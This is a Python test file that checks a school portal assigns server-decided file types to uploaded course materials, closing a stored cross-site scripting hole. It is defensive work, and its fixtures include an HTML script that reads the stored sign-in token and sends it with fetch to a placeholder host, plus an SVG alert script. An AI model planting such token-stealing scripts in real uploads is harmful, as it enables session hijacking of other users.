"""A study file goes out as a type this server decided, never the uploader's.

The portals open a course material as a ``blob:`` URL of the type the file
endpoint names — a new tab on the principal's Courses and Study Material
screens, a frame on the staff Resources screen — and a blob: URL has the
portal's origin, where the sign-in tokens are kept. ``file_type`` was free
text, repeated back verbatim, and only the extension was checked (SVG allowed),
so a teacher could upload ``Ch1.pdf`` as ``text/html`` with a script in it and
take over the session of the principal who pressed View.
"""

from __future__ import annotations

import asyncio
import base64
import os
import sys
import uuid
from datetime import UTC, datetime
from pathlib import Path
from types import SimpleNamespace

import pytest
from fastapi import BackgroundTasks

_HERE = Path(__file__).resolve()
sys.path.insert(0, str(_HERE.parents[1]))
sys.path.insert(0, str(_HERE.parents[3] / "libs" / "py-common"))
os.environ.setdefault("DATABASE_URL", "postgresql+asyncpg://u:p@localhost/db")
os.environ.setdefault("JWT_SECRET_KEY", "test-secret-key-0123456789abcdef")

from app.api.routes import course_materials as cm  # noqa: E402
from app.schemas import CourseMaterialCreate  # noqa: E402
from skolar_common.exceptions import ValidationError  # noqa: E402
from skolar_common.rbac import Principal, Role  # noqa: E402

SCHOOL = str(uuid.uuid4())
HTML = b"<!doctype html><script>fetch('//x/'+localStorage.getItem('t'))</script>"
SVG = b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'
PDF = b"%PDF-1.7\n1 0 obj<<>>endobj\n"
PNG = b"\x89PNG\r\n\x1a\n" + b"\0" * 32


def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def _teacher() -> Principal:
    return Principal(user_id=str(uuid.uuid4()), school_id=SCHOOL, role=Role.TEACHER)


class _Repo:
    rows: list = []

    def __init__(self, _db):
        pass

    async def create(self, **kw):
        row = SimpleNamespace(id=str(uuid.uuid4()), created_at=datetime.now(UTC), **kw)
        _Repo.rows.append(row)
        return row

    async def get(self, _id):
        return _Repo.rows[-1] if _Repo.rows else None


class _Db:
    async def commit(self):
        pass


def _upload(monkeypatch, name: str, claimed: str, data: bytes):
    async def ok(*_a, **_k):
        return None

    monkeypatch.setattr(cm, "assert_section_in_scope", ok)
    monkeypatch.setattr(cm, "assert_teaches_subject", ok)
    monkeypatch.setattr(cm, "active_school_id", lambda _p: SCHOOL)
    monkeypatch.setattr(cm, "CourseMaterialRepository", _Repo)
    monkeypatch.setattr(cm, "_ser", lambda r: dict(vars(r)))
    stored = {}

    def store(**kw):
        # The object in storage is labelled with the type too (s3 serves it).
        stored["content_type"] = kw["content_type"]
        return kw["raw_b64"]

    monkeypatch.setattr(cm, "store_upload", store)
    _Repo.rows = []
    body = CourseMaterialCreate(title="Chapter 1", file_name=name, file_type=claimed,
                                file_size=len(data), file_data=_b64(data))
    out = asyncio.run(cm.create_material(body, BackgroundTasks(), principal=_teacher(), db=_Db()))
    assert stored["content_type"] == out.file_type
    return out


def test_html_named_pdf_is_refused(monkeypatch):
    with pytest.raises(ValidationError):
        _upload(monkeypatch, "Ch1.pdf", "text/html", HTML)
    assert _Repo.rows == []


def test_a_real_pdf_is_stored_as_a_pdf_whatever_it_claimed(monkeypatch):
    out = _upload(monkeypatch, "Ch1.pdf", "text/html", PDF)
    assert out.file_type == "application/pdf"
    assert _Repo.rows[-1].file_type == "application/pdf"


def test_an_svg_is_kept_only_as_a_download(monkeypatch):
    out = _upload(monkeypatch, "diagram.svg", "image/svg+xml", SVG)
    assert out.file_type == "application/octet-stream"


def test_a_photo_is_served_as_what_its_bytes_are():
    assert cm.material_type("photo.jpg", _b64(PNG)) == "image/png"
    assert cm.material_type("photo.png", "data:image/png;base64," + _b64(PNG)) == "image/png"
    with pytest.raises(ValidationError):
        cm.material_type("photo.png", _b64(PDF))
    with pytest.raises(ValidationError):
        cm.material_type("photo.webp", _b64(SVG))


def test_other_files_get_their_extensions_type():
    assert cm.material_type("notes.docx", _b64(b"PK\x03\x04")) == (
        "application/vnd.openxmlformats-officedocument.wordprocessingml.document")
    assert cm.material_type("notes.txt", _b64(HTML)) == "text/plain"


def test_a_file_stored_before_the_check_is_not_served_as_it_claimed(monkeypatch):
    """Rows already in the database carry whatever their upload said."""
    monkeypatch.setattr(cm, "CourseMaterialRepository", _Repo)
    for name, data, claimed, served in (
        ("Ch1.pdf", HTML, "text/html", "application/octet-stream"),
        ("diagram.svg", SVG, "image/svg+xml", "application/octet-stream"),
        ("photo.png", PNG, "text/html", "image/png"),
        ("Ch1.pdf", PDF, "application/pdf", "application/pdf"),
    ):
        _Repo.rows = [SimpleNamespace(file_name=name, file_type=claimed, file_data=_b64(data),
                                      section_id=None, visible_to_students=True)]
        out = asyncio.run(cm.download_material("m", principal=_teacher(), db=_Db()))
        assert out["file_type"] == served, name
